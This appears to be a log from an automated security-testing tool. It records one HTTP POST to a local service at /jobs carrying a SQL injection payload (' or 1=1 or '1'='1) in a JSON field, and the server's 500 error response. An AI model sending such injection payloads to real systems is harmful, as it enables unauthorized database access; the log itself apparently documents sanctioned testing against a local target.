# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: bypass_lowercase_or_self_closi
- **Call ID**: 3IcdpngsigeFmHAHoM4NeUuQjcc

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "'' or 1=1 or ''1''=''1"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (260 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 34

{"job_type": "' or 1=1 or '1'='1"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 106ns, connect: 269.672µs, server: 2.293589ms, total: 2.943884ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:260] saved to /home/djx/yakit-projects/temp/http-request-4224488854.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-4283379209.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Thu, 03 Dec 2026 05:32:55 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
